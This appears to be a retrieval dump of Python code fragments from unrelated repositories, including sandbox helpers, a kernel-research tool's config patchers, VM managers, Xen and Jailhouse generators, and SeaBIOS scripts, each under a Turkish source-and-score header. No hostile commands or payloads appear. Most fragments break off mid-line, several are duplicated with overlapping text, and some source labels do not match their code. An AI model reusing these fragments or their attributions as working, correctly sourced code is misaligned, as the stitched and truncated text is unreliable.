def _check_method_return(msg, signature=None):
        if msg.message_type == MessageType.ERROR:
            raise DBusError._from_message(msg)
        elif msg.message_type != MessageType.METHOD_RETURN:
            raise DBusError(ErrorType.CLIENT_ERROR, "method call didnt return a method return", msg)
        elif signature is not None and msg.signature != signature:
            raise DBusError(ErrorType.CLIENT_ERROR, f'method call returned unexpected signature: "{msg.signature}"', msg)

    def _add_method(self, intr_method):
        raise NotImplementedError("this must be implemented in the inheriting class")

    def _add_property(self, intr_property):
        raise NotImplementedError("this must be implemented in the inheriting class")

    def _message_handler(self, msg):
        if (
            not msg._matches(message_type=MessageType.SIGNAL, interface=self.introspection.na

# --------------------------------------------------------------------
# KAYNAK: github.com/swe-train/kevoreilly__capev2 (puan 606.5)
def check(self):
        """Check."""
        return True

    def execute(self, cmd):
        """Start an executable for analysis.
        @param path: executable path
        @param args: executable arguments
        @return: process pid
        """
        p = Process()
        if not p.execute(cmd):
            raise CuckooPackageError("Unable to execute the initial process, analysis aborted")

        return p.pid

    def package_files(self):
        """A list of files to upload to host.
        The list should be a list of tuples (<path on guest>, <name of file in package_files folder>).
        (package_files is a folder that will be created in analysis folder).
        """
        return None

    def finish(self):
        """Finish run.
        If specified to do so, this method dumps the memory of
        all running processes.
        """
        if self.options.get("proc

# --------------------------------------------------------------------
# KAYNAK: github.com/martins3/martins3.github.io (puan 600.5)
def get_qemu_pid(vm_dir: Path) -> str:
    """Check s/pid, t/pid, or pid file and verify process exists."""
    pid_files = [vm_dir / "s" / "pid", vm_dir / "t" / "pid", vm_dir / "pid"]
    for pf in pid_files:
        if pf.exists():
            try:
                pid = pf.read_text().strip()
                if (Path("/proc") / pid / "status").exists():
                    return pid
            except (OSError, ValueError):
                pass
    return ""


def read_cpu_ticks(pid: str) -> tuple[int, float] | None:
    """Return (utime+stime, monotonic_time) for a process.

    /proc/<pid>/stat format: pid (comm) state ...  The comm field may contain
    spaces and parentheses, so we split after the final ')'.
    """
    try:
        text = (Path("/proc") / pid / "stat").read_text()
        idx = text.rfind(")")
        if idx == -1:
            return None
        fields = text[id

# --------------------------------------------------------------------
# KAYNAK: github.com/martins3/martins3.github.io (puan 600.5)
def format_snapshot_date(vm_dir: Path) -> str:
    """Return the date of the newest disk snapshot created by the backup action."""
    bak_files = list((vm_dir / "img").glob("boot*.bak"))
    if not bak_files:
        return ""
    newest = max(bak_files, key=lambda p: p.stat().st_mtime)
    ts = newest.stat().st_mtime
    return subprocess.run(
        ["date", "+%Y %m %d", "--date", f"@{int(ts)}"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()


def main() -> int:
    global_config_dir = Path.home() / ".config" / "collei"
    try:
        global_config = GlobalConfig.load(global_config_dir)
    except (OSError, RuntimeError) as error:
        print("global config not setup or vm dir missing", file=sys.stderr)
        print(f"error: {error}", file=sys.stderr)
        return 1

    all_vm_dir = global_config.vm_root
    if not all_vm_dir.is_dir(

# --------------------------------------------------------------------
# KAYNAK: github.com/martins3/martins3.github.io (puan 600.5)
def action_setup_vmware(context: ActionContext, args: Sequence[str]) -> None:
    del args
    values = {"bios": "ovmf_binary", "netdev": "vmxnet3", "boot": "ide", "sata": "1"}
    context.vm.config.options.set_many(values)


def action_tty3(context: ActionContext, args: Sequence[str]) -> None:
    del args
    print(f"Sending Ctrl+Alt+F3 to {context.vm.config.name} ...")
    socket = context.vm.qemu_directory / "hmp"
    hmp_command(socket, "sendkey ctrl-alt-f3")


def action_unplug_disk(context: ActionContext, args: Sequence[str]) -> None:
    del args
    socket = context.vm.qemu_directory / "hmp"
    hmp_command(socket, "device_del hp_disk0")
    counter = context.vm.qemu_directory / "hp_disk_counter"
    counter.write_text("0\n")


def action_clone_vm_auto(context: ActionContext, args: Sequence[str]) -> None:
    if len(args) != 1:
        raise ColleiError("clone_vm_auto requires a

# --------------------------------------------------------------------
# KAYNAK: github.com/martins3/martins3.github.io (puan 600.5)
def action_unplug_disk(context: ActionContext, args: Sequence[str]) -> None:
    del args
    socket = context.vm.qemu_directory / "hmp"
    hmp_command(socket, "device_del hp_disk0")
    counter = context.vm.qemu_directory / "hp_disk_counter"
    counter.write_text("0\n")


def action_clone_vm_auto(context: ActionContext, args: Sequence[str]) -> None:
    if len(args) != 1:
        raise ColleiError("clone_vm_auto requires a new VM name")
    target = context.collei.global_config.vm_root / args[0]
    if target.exists():
        raise ColleiError(f"VM already exists: {target}")
    source_active = context.vm.active
    if source_active and not _confirm(context, "vm is alive, be careful"):
        return
    print(f"cp -r {context.vm.directory} {target}")
    context.runner.run(["cp", "-r", context.vm.directory, target])
    target_options = context.collei.vm(target.name).config.options

# --------------------------------------------------------------------
# KAYNAK: github.com/martins3/martins3.github.io (puan 600.5)
def action_clone_vm_auto(context: ActionContext, args: Sequence[str]) -> None:
    if len(args) != 1:
        raise ColleiError("clone_vm_auto requires a new VM name")
    target = context.collei.global_config.vm_root / args[0]
    if target.exists():
        raise ColleiError(f"VM already exists: {target}")
    source_active = context.vm.active
    if source_active and not _confirm(context, "vm is alive, be careful"):
        return
    print(f"cp -r {context.vm.directory} {target}")
    context.runner.run(["cp", "-r", context.vm.directory, target])
    target_options = context.collei.vm(target.name).config.options
    target_options.remove("ip")
    new_id = context.collei.allocate_guest_id()
    target_options.set_many({"id": str(new_id), "uuid": str(uuid.uuid4())})
    if source_active:
        for pid_file in target.glob("*/pid"):
            pid_file.unlink()
    new_vm = context.c

# --------------------------------------------------------------------
# KAYNAK: github.com/martins3/martins3.github.io (puan 600.5)
def _serial_layout(context: ActionContext) -> SerialLayout:
    return build_serial_layout_for_options(
        context.vm.qemu_directory,
        context.vm.config.options,
    )


def _serial_backend(
    context: ActionContext, qmp: QmpClient, channel: str
) -> tuple[str, str]:
    layout = _serial_layout(context)
    configured = layout.channel(channel)
    devices = {
        device["label"]: device["filename"] for device in qmp.execute("query-chardev")
    }
    # GDB converts stdio to independent sockets without changing the config.
    for label in (configured.chardev_id, layout.backend_id(configured)):
        if label in devices:
            return label, devices[label]
    raise ColleiError(f"serial channel backend does not exist: {channel}")


def _unix_socket_path(filename: str) -> str | None:
    filename = filename.removeprefix("disconnected:")
    if filename.startswith("

# --------------------------------------------------------------------
# KAYNAK: github.com/seclab-ucr/koobe (puan 591.0)
def check_argument(self, key, args):
        if hasattr(args, key):
            return True
        self.parser.print_help()
        print("require %s" % key)
        sys.exit(1)

    def getEnv(self, name):
        v = os.environ.get(name)
        if not v:
            print("please set the environment variable %s" % name)
            sys.exit(1)
        return v

    def s2edir(self):
        return self.getEnv("S2EDIR")

    def execute(self, args):
        subprocess.run(args, check=True)

    def check_output(self, args):
        completed = subprocess.run(args, stdout=subprocess.PIPE)
        return completed.stdout

    def getFullPath(self, path, isdir=False):
        fullPath = os.path.abspath(path)
        if not os.path.exists(fullPath):
            logger.error("%s does not exist" % path)
            sys.exit(1)
        if isdir:
            if not os.path.isdir(fullpath)

# --------------------------------------------------------------------
# KAYNAK: github.com/seclab-ucr/koobe (puan 591.0)
def check_output(self, args):
        completed = subprocess.run(args, stdout=subprocess.PIPE)
        return completed.stdout

    def getFullPath(self, path, isdir=False):
        fullPath = os.path.abspath(path)
        if not os.path.exists(fullPath):
            logger.error("%s does not exist" % path)
            sys.exit(1)
        if isdir:
            if not os.path.isdir(fullpath):
                logger.error("%s is not dir" % path)
                sys.exit(1)
        return fullPath
        

class ProjectCommand(Command):
    def __init__(self, parser):
        super(ProjectCommand, self).__init__(parser)
        parser.add_argument("-p",
                            "--project",
                            dest='project',
                            required=True,
                            help="project path")
        self.project_dir = None

    def loads(self, path):

# --------------------------------------------------------------------
# KAYNAK: github.com/seclab-ucr/koobe (puan 591.0)
def patch_plugins(self, content):
        try:
            index = content.index("pluginsConfig.%s" %
                                  "ModuleExecutionDetector")
            index = content.index('{', index)
            content = content[:index + 1] + '''\n    mod_1 = {
        moduleName = "vmlinux",
        kernelMode = true,
    },\n''' + content[index + 1:]
        except ValueError as e:
            pass
        return content

    def patch_launch(self, args):
       content = self.loadconfig("launch-s2e.sh")
       replacement = "export S2E_CONFIG=${ENV_DIR}/projects/%s/s2e-config.lua" % args.project
       content = content.replace("export S2E_CONFIG=s2e-config.lua",
                                 replacement, 1)
       content = content.replace("QEMU_MEMORY=", "QEMU_MEMORY=1024M #", 2)
       if args.syzkaller:
           content = content.replace(
               "-serial

# --------------------------------------------------------------------
# KAYNAK: github.com/seclab-ucr/koobe (puan 591.0)
def patch_launch(self, args):
       content = self.loadconfig("launch-s2e.sh")
       replacement = "export S2E_CONFIG=${ENV_DIR}/projects/%s/s2e-config.lua" % args.project
       content = content.replace("export S2E_CONFIG=s2e-config.lua",
                                 replacement, 1)
       content = content.replace("QEMU_MEMORY=", "QEMU_MEMORY=1024M #", 2)
       if args.syzkaller:
           content = content.replace(
               "-serial file:serial.txt",
               "-serial stdio -net user,host=10.0.2.10", 2)
       self.saveconfig(content, "launch-s2e.sh")

    def patch_bootstrap(self, args):
        if not args.force and os.path.exists(
                self.project_file("bootstrap.sh.backup")):
            return
        content = self.loadconfig("bootstrap.sh")

        if args.syzkaller:
            replacement = '''set -x
sudo ip link set enp0s3 up
sudo /sbin/

# --------------------------------------------------------------------
# KAYNAK: github.com/seclab-ucr/koobe (puan 591.0)
def patch_bootstrap(self, args):
        if not args.force and os.path.exists(
                self.project_file("bootstrap.sh.backup")):
            return
        content = self.loadconfig("bootstrap.sh")

        if args.syzkaller:
            replacement = '''set -x
sudo ip link set enp0s3 up
sudo /sbin/dhclient'''
            content = content.replace("set -x", replacement, 1)
            replacement = 'execute "{{TARGET}}"'
            content = content.replace('execute "./syz-fuzzer"', replacement, 1)
            replacement = "sudo ./${TARGET} 2>&1"
            content = content.replace("./${TARGET}  > /dev/null 2> /dev/null",
                                      replacement, 1)
            replacement = "# sudo swapoff -a"
            content = content.replace("sudo swapoff -a", replacement, 1)
            # 			replacement = '''${S2EGET} "syz-fuzzer"
            # ${S2EGET}

# --------------------------------------------------------------------
# KAYNAK: github.com/seclab-ucr/koobe (puan 591.0)
def patch_candidate(self):
        filename = "candidates.lua"
        path = self.project_file(filename)
        if os.path.exists(path):
            return

        template_path = os.path.join("template", filename)
        if not os.path.exists(template_path):
            print("not in the same directory of template")
            exit(1)
        if not os.path.exists(filename):
            print("Please use command pahole to generate targets first")
            exit(1)
        with open(template_path) as finput, \
          open(filename) as fobject,  \
          open(path, "w") as foutput:
            content = finput.read()
            targets = fobject.read()
            content = content.replace("{{TARGET_OBJECTS}}", targets)
            foutput.write(content)

    def validate(self, args):
        path = self.project_file("s2e-config.lua")
        with open(path) as f:

# --------------------------------------------------------------------
# KAYNAK: github.com/kevoreilly/capemon (puan 572.5)
def checked_out_branches(repo: str) -> Dict[str, str]:
    return {w["branch"]: w["path"] for w in worktrees(repo) if w.get("branch")}


def branch_exists(repo: str, branch: str) -> bool:
    return (
        subprocess.run(
            ["git", "-C", repo, "show-ref", "--verify", "--quiet", f"refs/heads/{branch}"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        ).returncode
        == 0
    )


def admin_dir(worktree_path: str) -> Optional[str]:
    """Resolve <git-common-dir>/worktrees/<id> for a linked worktree."""
    dot_git = os.path.join(worktree_path, ".git")
    if not os.path.isfile(dot_git):
        return None
    with open(dot_git, "r", encoding="utf-8") as fh:
        content = fh.read().strip()
    if not content.startswith("gitdir:"):
        return None
    path = content.split(":", 1)[1].strip()
    return path if os.path.isdir(path

# --------------------------------------------------------------------
# KAYNAK: github.com/kevoreilly/capemon (puan 572.5)
def detect_venv(repo: str) -> Optional[str]:
    """Return the bin/ directory of the project's virtualenv, if any.

    Resolved against the *main* worktree on purpose: poetry keys its
    virtualenvs by project path, so asking from inside a fresh worktree would
    point at an env that does not exist.
    """
    env_var = os.environ.get("VIRTUAL_ENV")
    candidates: List[str] = []
    if shutil.which("poetry"):
        out = run(["poetry", "env", "info", "--path"], cwd=repo, check=False).strip()
        if out:
            candidates.append(out)
    name = os.path.basename(repo.rstrip("/")).lower()
    candidates += sorted(glob.glob(os.path.join(os.path.expanduser("~"), ".cache", "pypoetry", "virtualenvs", f"{name}-*")))
    candidates += [os.path.join(repo, ".venv")]
    if env_var:
        candidates.append(env_var)
    for cand in candidates:
        binary = os.path.join(cand, "bi

# --------------------------------------------------------------------
# KAYNAK: github.com/kevoreilly/capemon (puan 572.5)
def process_core_runtimes():
    print("\n=======================================================")
    print("[*] Iniciando descarga de .NET Core / Modern .NET")
    print("=======================================================")
    for pkg in CORE_PACKAGES:
        print(f"\n[*] Consultando NuGet para: {pkg}...")
        versions = get_package_versions(pkg)
        print(f"[i] Total versiones encontradas: {len(versions)}")
        
        # Filtramos para limitar o procesar las versiones deseadas
        for ver in versions:
            dll_path = download_and_extract_core(pkg, ver)
            if dll_path and os.path.exists(dll_path):
                out_dir = os.path.dirname(dll_path)
                pdb_file = os.path.join(out_dir, "coreclr.pdb")
                if not os.path.exists(pdb_file):
                    print(f"    -> Obteniendo PDB para versión {ver}...")

# --------------------------------------------------------------------
# KAYNAK: github.com/kevoreilly/capemon (puan 572.5)
def process_framework_runtimes():
    print("\n=======================================================")
    print("[*] Iniciando extracción quirúrgica de .NET Framework")
    print("=======================================================")
    
    os.makedirs(TEMP_EXTRACT_DIR, exist_ok=True)
    
    for name, config in FRAMEWORK_INSTALLERS.items():
        print(f"\n[*] Procesando {name}...")
        installer_path = os.path.join(TEMP_EXTRACT_DIR, f"{name}_installer.exe")
        
        # Descargar instalador offline
        if not os.path.exists(installer_path):
            if not download_file(config["url"], installer_path):
                continue
        else:
            print(f"[=] Instalador ya descargado para {name}")

        temp_out = os.path.join(TEMP_EXTRACT_DIR, f"{name}_temp")
        os.makedirs(temp_out, exist_ok=True)

        dest_x86 = os.path.join(DEST_LIBRARY,

# --------------------------------------------------------------------
# KAYNAK: github.com/tsnake41/xen (puan 565.0)
def xenlight_golang_generate_types(path = None, types = None, comment = None):
    """
    Generate a .go file (types.gen.go by default)
    that contains a Go type for each type in types.
    """
    if path is None:
        path = 'types.gen.go'

    with open(path, 'w') as f:
        if comment is not None:
            f.write(comment)
        f.write('package xenlight\n\n')

        for ty in types:
            (tdef, extras) = xenlight_golang_type_define(ty)

            f.write(tdef)
            f.write('\n')

            # Append extra types
            for extra in extras:
                f.write(extra)
                f.write('\n')

def xenlight_golang_type_define(ty = None):
    """
    Generate the Go type definition of ty.

    Return a tuple that contains a string with the
    type definition, and a (potentially empty) list
    of extra definitions that are associated with

# --------------------------------------------------------------------
# KAYNAK: github.com/tsnake41/xen (puan 565.0)
def xenlight_golang_type_define(ty = None):
    """
    Generate the Go type definition of ty.

    Return a tuple that contains a string with the
    type definition, and a (potentially empty) list
    of extra definitions that are associated with
    this type.
    """
    if isinstance(ty, idl.Enumeration):
        return (xenlight_golang_define_enum(ty), [])

    elif isinstance(ty, idl.Aggregate):
        return xenlight_golang_define_struct(ty)

def xenlight_golang_define_enum(ty = None):
    s = ''
    typename = ''

    if ty.typename is not None:
        typename = xenlight_golang_fmt_name(ty.typename)
        s += 'type {0} int\n'.format(typename)

    # Start const block
    s += 'const(\n'

    for v in ty.values:
        name = xenlight_golang_fmt_name(v.name)
        s += '{0} {1} = {2}\n'.format(name, typename, v.value)

    # End const block
    s += ')\n'

    return s

# --------------------------------------------------------------------
# KAYNAK: github.com/tsnake41/xen (puan 565.0)
def xenlight_golang_define_enum(ty = None):
    s = ''
    typename = ''

    if ty.typename is not None:
        typename = xenlight_golang_fmt_name(ty.typename)
        s += 'type {0} int\n'.format(typename)

    # Start const block
    s += 'const(\n'

    for v in ty.values:
        name = xenlight_golang_fmt_name(v.name)
        s += '{0} {1} = {2}\n'.format(name, typename, v.value)

    # End const block
    s += ')\n'

    return s

def xenlight_golang_define_struct(ty = None, typename = None, nested = False):
    s = ''
    extras = []
    name = ''

    if typename is not None:
        name = xenlight_golang_fmt_name(typename)
    else:
        name = xenlight_golang_fmt_name(ty.typename)

    # Begin struct definition
    if nested:
        s += '{0} struct {{\n'.format(name)
    else:
        s += 'type {0} struct {{\n'.format(name)

    # Write struct fields
    for f in ty.f

# --------------------------------------------------------------------
# KAYNAK: github.com/tsnake41/xen (puan 565.0)
def xenlight_golang_define_struct(ty = None, typename = None, nested = False):
    s = ''
    extras = []
    name = ''

    if typename is not None:
        name = xenlight_golang_fmt_name(typename)
    else:
        name = xenlight_golang_fmt_name(ty.typename)

    # Begin struct definition
    if nested:
        s += '{0} struct {{\n'.format(name)
    else:
        s += 'type {0} struct {{\n'.format(name)

    # Write struct fields
    for f in ty.fields:
        if f.type.typename is not None:
            if isinstance(f.type, idl.Array):
                typename = f.type.elem_type.typename
                typename = xenlight_golang_fmt_name(typename)
                name     = xenlight_golang_fmt_name(f.name)

                s += '{0} []{1}\n'.format(name, typename)
            else:
                typename = f.type.typename
                typename = xenlight_golang_fmt_name(type

# --------------------------------------------------------------------
# KAYNAK: github.com/tsnake41/xen (puan 565.0)
def xenlight_golang_define_union(ty = None, struct_name = '', union_name = ''):
    """
    Generate the Go translation of a KeyedUnion.

    Define an unexported interface to be used as
    the type of the union. Then, define a struct
    for each field of the union which implements
    that interface.
    """
    s = ''
    extras = []

    interface_name = '{0}_{1}_union'.format(struct_name, ty.keyvar.name)
    interface_name = xenlight_golang_fmt_name(interface_name)

    s += 'type {0} interface {{\n'.format(interface_name)
    s += 'is{0}()\n'.format(interface_name)
    s += '}\n'

    extras.append(s)

    for f in ty.fields:
        if f.type is None:
            continue

        # Define struct
        name = '{0}_{1}_union_{2}'.format(struct_name, ty.keyvar.name, f.name)
        r = xenlight_golang_define_struct(f.type, typename=name)
        extras.append(r[0])
        extras

# --------------------------------------------------------------------
# KAYNAK: github.com/tsnake41/xen (puan 565.0)
def xenlight_golang_generate_helpers(path = None, types = None, comment = None):
    """
    Generate a .go file (helpers.gen.go by default)
    that contains helper functions for marshaling between
    C and Go types.
    """
    if path is None:
        path = 'helpers.gen.go'

    with open(path, 'w') as f:
        if comment is not None:
            f.write(comment)
        f.write('package xenlight\n\n')
        f.write('import (\n"unsafe"\n"errors"\n"fmt"\n)\n')

        # Cgo preamble
        f.write('/*\n')
        f.write('#cgo LDFLAGS: -lxenlight\n')
        f.write('#include <stdlib.h>\n')
        f.write('#include <libxl.h>\n')
        f.write('\n')

        for s in cgo_helpers_preamble:
            f.write(s)
            f.write('\n')

        f.write('*/\nimport "C"\n')

        for ty in types:
            if not isinstance(ty, idl.Struct):
                continue

# --------------------------------------------------------------------
# KAYNAK: github.com/uli/jailhouse (puan 518.5)
def check_input_listed(name, optional=False):
    set = inputs['files_opt']
    if optional is False:
        set = inputs['files']
        cpuvendor = get_cpu_vendor()
        if cpuvendor == 'GenuineIntel':
            set = set.union(inputs['files_intel'])
        elif cpuvendor == 'AuthenticAMD':
            set = set.union(inputs['files_amd'])

    for file in set:
        if fnmatch.fnmatch(name, file):
            return True
    raise RuntimeError('"' + name + '" is not a listed input file')


def input_open(name, mode='r', optional=False):
    check_input_listed(name, optional)
    try:
        f = open(root_dir + name, mode)
    except Exception as e:
        if optional:
            return open("/dev/null", mode)
        raise e
    return f


def input_listdir(dir, wildcards):
    for w in wildcards:
        check_input_listed(os.path.join(dir, w))
    dirs = os.listdir(root_

# --------------------------------------------------------------------
# KAYNAK: github.com/uli/jailhouse (puan 518.5)
def ioports_search_pci_devices(tree):
    ret = []

    if tree.region and bdf_regex.match(tree.region.typestr):
        ret.append(tree.region)
    else:
        for subtree in tree:
            ret += ioports_search_pci_devices(subtree)

    return ret


def parse_ioports():
    tree = IORegionTree.parse_io_file('/proc/ioports', PortRegion)

    pm_timer_base = tree.find_regions_by_name('ACPI PM_TMR')
    if len(pm_timer_base) != 1:
        raise RuntimeError('Found %u entries for ACPI PM_TMR (expected 1)' %
                           len(pm_timer_base))
    pm_timer_base = pm_timer_base[0].start

    leaves = tree.get_leaves()

    # Never expose PCI config space ports to the user
    leaves = list(filter(lambda p: p.start != 0xcf8, leaves))

    # Drop everything above 0xd00
    leaves = list(filter(lambda p: p.start < 0xd00, leaves))

    whitelist = [
        0x40,   # PIT

# --------------------------------------------------------------------
# KAYNAK: github.com/uli/jailhouse (puan 518.5)
def parse_pcidevices():
    devices = []
    basedir = '/sys/bus/pci/devices'
    list = input_listdir(basedir, ['*/config'])
    for dir in list:
        d = PCIDevice.parse_pcidevice_sysfsdir(basedir, dir)
        if d is not None:
            devices.append(d)
    return devices


def parse_madt():
    f = input_open('/sys/firmware/acpi/tables/APIC', 'rb')
    signature = f.read(4)
    if signature != b'APIC':
        raise RuntimeError('MADT: incorrect input file format %s' % signature)
    (length,) = struct.unpack('<I', f.read(4))
    f.seek(44)
    length -= 44
    ioapics = []

    while length > 0:
        offset = 0
        (struct_type, struct_len) = struct.unpack('<BB', f.read(2))
        offset += 2
        length -= struct_len

        if struct_type == 1:
            (id, address, gsi_base) = struct.unpack('<BxII', f.read(10))
            offset += 10
            ioapics.a

# --------------------------------------------------------------------
# KAYNAK: github.com/uli/jailhouse (puan 518.5)
def parse_pcicaps(dir):
        caps = []
        has_extended_caps = False
        f = input_open(os.path.join(dir, 'config'), 'rb')
        f.seek(0x06)
        (status,) = struct.unpack('<H', f.read(2))
        # capability list supported?
        if (status & (1 << 4)) == 0:
            f.close()
            return caps
        # walk capability list
        f.seek(0x34)
        (next,) = struct.unpack('B', f.read(1))
        while next != 0:
            cap = next
            msix_address = 0
            f.seek(cap)
            (id, next) = struct.unpack('<BB', f.read(2))
            id = PCI_CAP_ID(id)
            if id == PCI_CAP_ID.PM:
                # this cap can be handed out completely
                len = 8
                flags = PCICapability.RW
            elif id == PCI_CAP_ID.MSI:
                # access will be moderated by hypervisor
                len = 10

# --------------------------------------------------------------------
# KAYNAK: github.com/uli/jailhouse (puan 518.5)
def parse_pcidevice_sysfsdir(basedir, dir):
        dpath = os.path.join(basedir, dir)
        f = input_open(os.path.join(dpath, 'config'), 'rb')
        (vendor_device,) = struct.unpack('<I', f.read(4))
        if vendor_device == 0xffffffff:
            print('WARNING: Ignoring apparently disabled PCI device %s' % dir)
            return None
        f.seek(0x0A)
        (classcode,) = struct.unpack('<H', f.read(2))
        f.close()
        if classcode == 0x0604:
            type = 'JAILHOUSE_PCI_TYPE_BRIDGE'
        else:
            type = 'JAILHOUSE_PCI_TYPE_DEVICE'
        a = dir.split(':')
        domain = int(a[0], 16)
        bus = int(a[1], 16)
        df = a[2].split('.')
        bars = PCIBARs(dpath)
        caps = PCICapability.parse_pcicaps(dpath)
        return PCIDevice(type, domain, bus, int(df[0], 16), int(df[1], 16),
                         bars, caps, dpath)

# --------------------------------------------------------------------
# KAYNAK: github.com/aria-iu/zyc_rtos (puan 509.5)
def parse_pcidevices():
    int_src_cnt = 0
    devices = []
    caps = []
    basedir = '/sys/bus/pci/devices'
    list = input_listdir(basedir, ['*/config'])
    for dir in list:
        d = PCIDevice.parse_pcidevice_sysfsdir(basedir, dir)
        if d is not None:
            if d.caps:
                duplicate = False
                # look for duplicate capability patterns
                for d2 in devices:
                    if d2.caps == d.caps:
                        # reused existing capability list, but record all users
                        d2.caps[0].comments.append(str(d))
                        d.caps_start = d2.caps_start
                        duplicate = True
                        break
                if not duplicate:
                    d.caps[0].comments.append(str(d))
                    d.caps_start = len(caps)
                    caps.extend(d.caps)

# --------------------------------------------------------------------
# KAYNAK: github.com/bonzini/seabios (puan 506.5)
def aml_processor_start(offset):
    #0x5B 0x83 ProcessorOp PkgLength NameString ProcID
    if ((aml[offset] != 0x5B) or (aml[offset + 1] != 0x83)):
        die( "Name offset 0x%x: expected 0x5B 0x83 actual 0x%x 0x%x" %
             (offset, aml[offset], aml[offset + 1]));
    return offset

def aml_processor_string(offset):
    #0x5B 0x83 ProcessorOp PkgLength NameString ProcID
    start = aml_processor_start(offset)
    offset += 2
    pkglenbytes = aml_pkglen_bytes(offset)
    offset += pkglenbytes
    return offset

def aml_processor_end(offset):
    start = aml_processor_start(offset)
    offset += 2
    pkglenbytes = aml_pkglen_bytes(offset)
    pkglen = aml_pkglen(offset)
    return offset + pkglen

lineno = 0
for line in fileinput.input():
    # Strip trailing newline
    line = line.rstrip();
    # line number and debug string to output in case of errors
    lineno = lineno + 1

# --------------------------------------------------------------------
# KAYNAK: github.com/bonzini/seabios (puan 506.5)
def aml_processor_string(offset):
    #0x5B 0x83 ProcessorOp PkgLength NameString ProcID
    start = aml_processor_start(offset)
    offset += 2
    pkglenbytes = aml_pkglen_bytes(offset)
    offset += pkglenbytes
    return offset

def aml_processor_end(offset):
    start = aml_processor_start(offset)
    offset += 2
    pkglenbytes = aml_pkglen_bytes(offset)
    pkglen = aml_pkglen(offset)
    return offset + pkglen

lineno = 0
for line in fileinput.input():
    # Strip trailing newline
    line = line.rstrip();
    # line number and debug string to output in case of errors
    lineno = lineno + 1
    debug = "input line %d: %s" % (lineno, line)
    #ASL listing: space, then line#, then ...., then code
    pasl = re.compile('^\s+([0-9]+)\.\.\.\.\s*')
    m = pasl.search(line)
    if (m):
        add_asl(lineno, pasl.sub("", line));
    # AML listing: offset in hex, then ...., then code

# --------------------------------------------------------------------
# KAYNAK: github.com/bonzini/seabios (puan 506.5)
def aml_processor_end(offset):
    start = aml_processor_start(offset)
    offset += 2
    pkglenbytes = aml_pkglen_bytes(offset)
    pkglen = aml_pkglen(offset)
    return offset + pkglen

lineno = 0
for line in fileinput.input():
    # Strip trailing newline
    line = line.rstrip();
    # line number and debug string to output in case of errors
    lineno = lineno + 1
    debug = "input line %d: %s" % (lineno, line)
    #ASL listing: space, then line#, then ...., then code
    pasl = re.compile('^\s+([0-9]+)\.\.\.\.\s*')
    m = pasl.search(line)
    if (m):
        add_asl(lineno, pasl.sub("", line));
    # AML listing: offset in hex, then ...., then code
    paml = re.compile('^([0-9A-Fa-f]+)\.\.\.\.\s*')
    m = paml.search(line)
    if (m):
        add_aml(m.group(1), paml.sub("", line))

# Now go over code
# Track AML offset of a previous non-empty ASL command
prev_aml_offset = -

# --------------------------------------------------------------------
# KAYNAK: github.com/bonzini/seabios (puan 506.5)
def checksum(data):
    ords = map(ord, data)
    return sum(ords)

def main():
    inname = sys.argv[1]
    outname = sys.argv[2]

    # Read data in
    f = open(inname, 'rb')
    data = f.read()
    count = len(data)

    # Pad to a 512 byte boundary
    data += "\0" * (alignpos(count, 512) - count)
    count = len(data)

    # Check if a pci header is present
    pcidata = ord(data[24:25]) + (ord(data[25:26]) << 8)
    if pcidata != 0:
        data = data[:pcidata + 16] + chr(count/512) + chr(0) + data[pcidata + 18:]

    # Fill in size field; clear checksum field
    data = data[:2] + chr(count/512) + data[3:6] + "\0" + data[7:]

    # Checksum rom
    newsum = (256 - checksum(data)) & 0xff
    data = data[:6] + chr(newsum) + data[7:]

    # Write new rom
    f = open(outname, 'wb')
    f.write(data)

if __name__ == '__main__':
    main()

# --------------------------------------------------------------------
# KAYNAK: github.com/bonzini/seabios (puan 506.5)
def calibrateserialwrite(outfile, byteadjust):
    # Build 4000 bytes of dummy data.
    data = "0123456789" * 4 + "012345678" + "\n"
    data = data * 80
    while 1:
        st = time.time()
        outfile.write(data)
        outfile.flush()
        et = time.time()
        sys.stdout.write(
            "Wrote %d - %.1fus per char (theory states %.1fus)\n" % (
                len(data), (et-st) / len(data) * 1000000, byteadjust * 1000000))
        sys.stdout.flush()
        time.sleep(3)

def calibrateserialread(infile, byteadjust):
    starttime = lasttime = 0
    totalchars = 0
    while 1:
        select.select([infile], [], [])
        d = infile.read(4096)
        curtime = time.time()
        if curtime - lasttime > 1.0:
            if starttime and totalchars:
                sys.stdout.write(
                    "Calibrating on %d bytes - %.1fus per char"
                    "

# --------------------------------------------------------------------
# KAYNAK: github.com/bonzini/seabios (puan 506.5)
def calibrateserialread(infile, byteadjust):
    starttime = lasttime = 0
    totalchars = 0
    while 1:
        select.select([infile], [], [])
        d = infile.read(4096)
        curtime = time.time()
        if curtime - lasttime > 1.0:
            if starttime and totalchars:
                sys.stdout.write(
                    "Calibrating on %d bytes - %.1fus per char"
                    " (theory states %.1fus)\n" % (
                        totalchars,
                        float(lasttime - starttime) * 1000000 / totalchars,
                        byteadjust * 1000000))
            totalchars = 0
            starttime = curtime
        else:
            totalchars += len(d)
        lasttime = curtime

def readserial(infile, logfile, byteadjust):
    lasttime = 0
    while 1:
        # Read data
        try:
            res = select.select([infile, sys.stdin], [], [])

# --------------------------------------------------------------------
# KAYNAK: github.com/b33do/poof (puan 504.0)
def handle_vm_action(self, action):
        success = False
        message = ""
        try:
            subprocess.check_call(["virsh", "-c", "qemu:///system", action, "win11-gaming"])
            success = True
            message = f"VM successfully {action}ed."
        except Exception as e:
            message = str(e)

        self.send_json({"success": success, "message": message})

    def handle_toggle_mode(self):
        # Read current mode
        vm_mode = "display"
        try:
            with open("/home/lani/Documents/Poof/kvm-build/win11-gaming.xml", "r") as f:
                content = f.read()
                if "<graphics" not in content or "type='none'" in content or "model type='none'" in content:
                    vm_mode = "headless"
        except Exception:
            pass

        target_mode = "headless" if vm_mode == "display" else "display"
        s

# --------------------------------------------------------------------
# KAYNAK: github.com/b33do/poof (puan 504.0)
def patch_xml():
    # 1. Dump the current XML
    xml_data = subprocess.check_output(["virsh", "-c", "qemu:///system", "dumpxml", "win11-gaming"]).decode("utf-8")
    root = ET.fromstring(xml_data)

    # 2. Modify CPU section
    cpu = root.find("cpu")
    if cpu is not None:
        cpu.set("migratable", "off")
        
        # Ensure cache mode='passthrough'
        cache = cpu.find("cache")
        if cache is None:
            cache = ET.SubElement(cpu, "cache")
        cache.set("mode", "passthrough")
        
        # Ensure features
        features_to_set = {
            "hypervisor": "disable",
            "svm": "require",
            "x2apic": "disable",
            "topoext": "require"
        }
        
        # Remove existing features that we want to manage to avoid duplicates
